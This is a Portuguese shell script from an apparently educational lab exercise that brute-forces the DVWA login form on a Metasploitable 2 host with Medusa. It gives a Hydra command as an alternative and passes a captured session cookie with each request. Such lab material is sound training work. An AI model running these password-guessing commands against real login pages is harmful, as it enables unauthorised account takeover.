#!/usr/bin/env bash
# =============================================================================
# Cenário 2 - Força bruta em formulário web (DVWA) com Medusa
# Alvo: DVWA rodando no Metasploitable 2 (http na porta 80)
# Página: /dvwa/vulnerabilities/brute/ (nível de segurança "low")
# Uso educacional em laboratório ISOLADO (rede host-only).
# =============================================================================
#
# IMPORTANTE: formulários web exigem que o Medusa envie o cookie de sessão
# (PHPSESSID) e o token de segurança. Faça login manual no DVWA pelo navegador
# do Kali, abra o DevTools (F12 > Application/Storage > Cookies) e copie o
# valor de PHPSESSID e de 'security' (deve estar em "low").
#
# Para formulários HTTP, muita gente acha o Hydra mais direto. Deixei abaixo as
# duas formas: Medusa (módulo web-form) e Hydra (http-get-form) como alternativa.

ALVO="192.168.56.102"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"

# Cole aqui o seu cookie de sessão capturado no navegador:
PHPSESSID="COLE_SEU_PHPSESSID_AQUI"
SECURITY="low"

echo "[*] Força bruta no formulário de login do DVWA em ${ALVO}"
echo

# ---------------------------------------------------------------------------
# Opção A) Medusa com o módulo http (web-form)
# ---------------------------------------------------------------------------
medusa -h "${ALVO}" -U "${USUARIOS}" -P "${SENHAS}" -M http -m DIR:/dvwa/vulnerabilities/brute/ \
  -m FORM:"username=%u&password=%p&Login=Login" \
  -m FORM-DATA:"GET" \
  -m DENY-SIGNAL:"Username and/or password incorrect" \
  -m HEADER:"Cookie: security=${SECURITY}; PHPSESSID=${PHPSESSID}" \
  -t 2 -f -v 4

# ---------------------------------------------------------------------------
# Opção B) Alternativa com Hydra (geralmente mais simples para HTTP form)
# ---------------------------------------------------------------------------
# hydra -L "${USUARIOS}" -P "${SENHAS}" "${ALVO}" http-get-form \
#   "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: security=${SECURITY}; PHPSESSID=${PHPSESSID}"

echo
echo "[*] Procure por 'ACCOUNT FOUND' (Medusa) ou linhas de sucesso (Hydra)."
